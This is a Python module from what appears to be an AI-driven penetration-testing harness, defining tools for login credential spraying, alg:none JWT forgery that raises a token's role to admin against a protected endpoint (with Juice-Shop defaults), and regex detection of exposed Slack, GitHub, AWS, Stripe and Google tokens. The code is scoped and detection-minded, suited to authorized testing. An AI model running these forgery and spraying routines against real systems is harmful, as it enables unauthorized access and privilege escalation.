"""Identity squad tools: credential testing and JWT forgery.

Deterministic plumbing recording to the blackboard; oracles decide the verdict.
All HTTP routes through the ScopedClient (proxy seam).
"""
from __future__ import annotations

import base64
import json
import re
import secrets
from typing import Any

from .. import tools as t
from ..harness.toolbox import ToolContext, Toolbox
from ._surface import login_target, object_target, tagged_target
from .webexploit import _token_of  # shared generic "a token was issued" detector

# SaaS-to-SaaS (non-human-identity) token shapes. Detection-only; a match is NEVER
# replayed against the issuing SaaS (that would send the credential off-box).
_NHI_PATTERNS = [
    ("slack", "bot-token", re.compile(r"xox[baprs]-[A-Za-z0-9\-]{10,}")),
    ("github", "pat", re.compile(r"gh[pousr]_[A-Za-z0-9]{36,}")),
    ("aws", "access-key", re.compile(r"AKIA[0-9A-Z]{16}")),
    ("stripe", "secret-key", re.compile(r"sk_live_[A-Za-z0-9]{24,}")),
    ("google", "oauth-token", re.compile(r"ya29\.[A-Za-z0-9_\-]{20,}")),
]


def scan_nhi_text(text: str) -> dict[str, Any]:
    """Pure helper (unit-testable): find the first SaaS-to-SaaS token in text."""
    for provider, kind, rx in _NHI_PATTERNS:
        m = rx.search(text)
        if m:
            return {"found": True, "provider": provider, "token_type": kind}
    return {"found": False, "provider": None, "token_type": None}

_LOGIN_SCHEMA = {
    "type": "object",
    "properties": {
        "email": {"type": "string", "description": "identity value (email or username) to try"},
        "password": {"type": "string"},
        "endpoint": {"type": "string", "description": "login route to POST to (optional; defaults to the discovered login surface)"},
    },
    "required": ["email", "password"],
    "additionalProperties": False,
}
_JWT_SCHEMA = {
    "type": "object",
    "properties": {"endpoint": {"type": "string", "description": "protected path to call with the forged token"}},
    "additionalProperties": False,
}
_NHI_SCHEMA = {
    "type": "object",
    "properties": {"path": {"type": "string", "description": "client bundle / response path to scan"}},
    "additionalProperties": False,
}


def _b64url_decode(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def _b64url_encode(obj: dict) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


_ERROR_MARKERS = ('"error"', "invalid token", "unauthorized", "jwt malformed",
                  "jwt expired", "forbidden")
_ERROR_ONLY_KEYS = {"error", "message", "status", "statuscode", "code"}


def _is_error_only_body(body: str) -> bool:
    """True when the body is just an error envelope — carries no protected data."""
    if not body:
        return False
    low = body.lower()
    try:
        obj = json.loads(body)
    except Exception:  # noqa: BLE001
        # Non-JSON body: treat as error-only if it reads like an error page.
        return any(m in low for m in _ERROR_MARKERS)
    if isinstance(obj, dict) and obj:
        if {k.lower() for k in obj.keys()} <= _ERROR_ONLY_KEYS:
            return True
        return False
    # Non-dict JSON (list/str/number) is not an authenticated resource body.
    return not bool(obj)


def _body_looks_authenticated(forged_body: str, legit_body: str,
                              legit_status: int, baseline_body: str) -> bool:
    """Forged response structurally carries authenticated data: it matches the legit
    (real-token) response shape, is not the unauthenticated baseline, and is not an
    error-only envelope (HIGH-13 13a — closes the HTTP-200-error false-confirm)."""
    if not forged_body or _is_error_only_body(forged_body):
        return False
    if forged_body == (baseline_body or ""):
        return False
    try:
        fobj = json.loads(forged_body)
    except Exception:  # noqa: BLE001
        fobj = None
    if legit_status == 200:
        try:
            lobj = json.loads(legit_body)
        except Exception:  # noqa: BLE001
            lobj = None
        if isinstance(fobj, dict) and isinstance(lobj, dict) and fobj:
            if "data" in lobj and "data" in fobj:
                return bool(fobj.get("data"))
            return len(set(fobj.keys()) & set(lobj.keys())) >= 1
        return False
    # No legit 200 reference available: accept only a non-empty dict carrying `data`.
    return bool(isinstance(fobj, dict) and fobj.get("data"))


def register_identity_tools(tb: Toolbox) -> None:
    @tb.tool(
        "try_login",
        "Attempt a login with a specific email + password (default-credential / spray check). "
        "Records whether a session token was issued.",
        _LOGIN_SCHEMA,
    )
    async def _try_login(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
        path, ident, pw_field = login_target(ctx, args)
        attempts = ctx.blackboard.setdefault("login_attempts", [])
        # Invalid-credential baseline (once) so the auth-success oracle can prove any token is
        # credential-dependent — not a session cookie issued to every caller.
        if not ctx.blackboard.get("_auth_baseline_done"):
            ctl = "rts-nouser-" + secrets.token_hex(4) + "@example.invalid"
            br, _ = await ctx.client.post(path, json={ident: ctl, pw_field: secrets.token_hex(8)})
            attempts.append({"label": "baseline:invalid-cred-control", "status": br.status_code,
                             "token": _token_of(br), "ex_index": len(ctx.client.log) - 1,
                             "baseline": True})
            ctx.blackboard["_auth_baseline_done"] = True
        r, _ = await ctx.client.post(path, json={ident: args["email"], pw_field: args["password"]})
        got = _token_of(r)
        attempts.append({
            "label": f"creds:{args['email']}", "status": r.status_code, "token": got,
            "ex_index": len(ctx.client.log) - 1,
        })
        ctx.blackboard["auth_target"] = f"POST {path}"
        return {"status": r.status_code, "token_obtained": got}

    @tb.tool(
        "jwt_none_forge",
        "Register+log in a disposable account, forge an alg:none JWT elevating role to admin, "
        "and call a protected endpoint with it. Records whether the forged token is accepted.",
        _JWT_SCHEMA,
    )
    async def _jwt_none(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
        # Random local-part so concurrent runs never collide (HIGH-13 13a).
        email = f"rts_jwt_{secrets.token_hex(6)}@slice.local"
        pw = "Sl1ce!Pass123"
        await t.register(ctx.client, email, pw)
        sess, _ = await t.login(ctx.client, email, pw)

        parts = sess.token.split(".")
        try:
            payload = json.loads(_b64url_decode(parts[1]))
        except Exception:  # noqa: BLE001
            payload = {"data": {}}
        # Elevate role in BOTH nested- and flat-claim shapes so either JWT layout is covered.
        if isinstance(payload.get("data"), dict):
            payload["data"]["role"] = "admin"
        if "role" in payload or "data" not in payload:
            payload["role"] = "admin"
        forged = f"{_b64url_encode({'typ': 'JWT', 'alg': 'none'})}.{_b64url_encode(payload)}."

        # Protected endpoint to attack with the forged token: an explicit arg, else a
        # discovered object-id route, else this account's own basket (Juice-Shop default).
        endpoint = object_target(ctx, args, default_path=f"/rest/basket/{sess.basket_id}")
        # Unauthenticated baseline (no token): proves the endpoint is access-controlled.
        rb, _ = await ctx.client.get(endpoint)
        baseline_status, baseline_body = rb.status_code, rb.text
        # Forged alg:none token — this request is the proof exchange.
        r, _ = await ctx.client.get(endpoint, headers={"Authorization": f"Bearer {forged}"})
        forged_ex_index = len(ctx.client.log) - 1
        forged_body = r.text
        # Legit control with the REAL signed token: what an authenticated body looks like.
        legit_r, _ = await ctx.client.get(endpoint, headers={"Authorization": f"Bearer {sess.token}"})
        legit_status, legit_body = legit_r.status_code, legit_r.text

        forged_is_error_body = _is_error_only_body(forged_body)
        body_authenticated = _body_looks_authenticated(
            forged_body, legit_body, legit_status, baseline_body)
        accepted = (r.status_code == 200 and baseline_status in (401, 403)
                    and body_authenticated and not forged_is_error_body)
        ctx.blackboard["forged"] = {
            "status": r.status_code, "baseline_status": baseline_status,
            "accepted": accepted, "endpoint": f"GET {endpoint}",
            "ex_index": forged_ex_index,  # the forged request (the proof)
            "forged_is_error_body": forged_is_error_body,
            "body_authenticated": body_authenticated,
        }
        return {"status": r.status_code, "baseline_status": baseline_status,
                "accepted": accepted, "body_authenticated": body_authenticated}

    @tb.tool(
        "scan_nhi_token",
        "Fetch a client bundle / response and scan it for an exposed SaaS-to-SaaS "
        "(non-human-identity) token (Slack / GitHub / AWS / Stripe / Google). Detection-only: "
        "a token found is NEVER replayed against its issuing service.",
        _NHI_SCHEMA,
    )
    async def _nhi(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
        path = tagged_target(ctx, args, tag="client_bundle", default="/main.js")
        try:
            r, _ = await ctx.client.get(path)
            text, status = r.text, r.status_code
        except Exception as e:  # noqa: BLE001
            ctx.blackboard["nhi"] = {"found": False, "error": str(e)}
            return {"found": False}
        hit = scan_nhi_text(text)
        hit.update({"source": f"GET {path}", "status": status,
                    "ex_index": len(ctx.client.log) - 1, "live_pivot": False})
        ctx.blackboard["nhi"] = hit
        # never echo the token itself back to the LLM — only its provider/shape
        return {"found": hit["found"], "provider": hit.get("provider"),
                "token_type": hit.get("token_type"), "status": status}
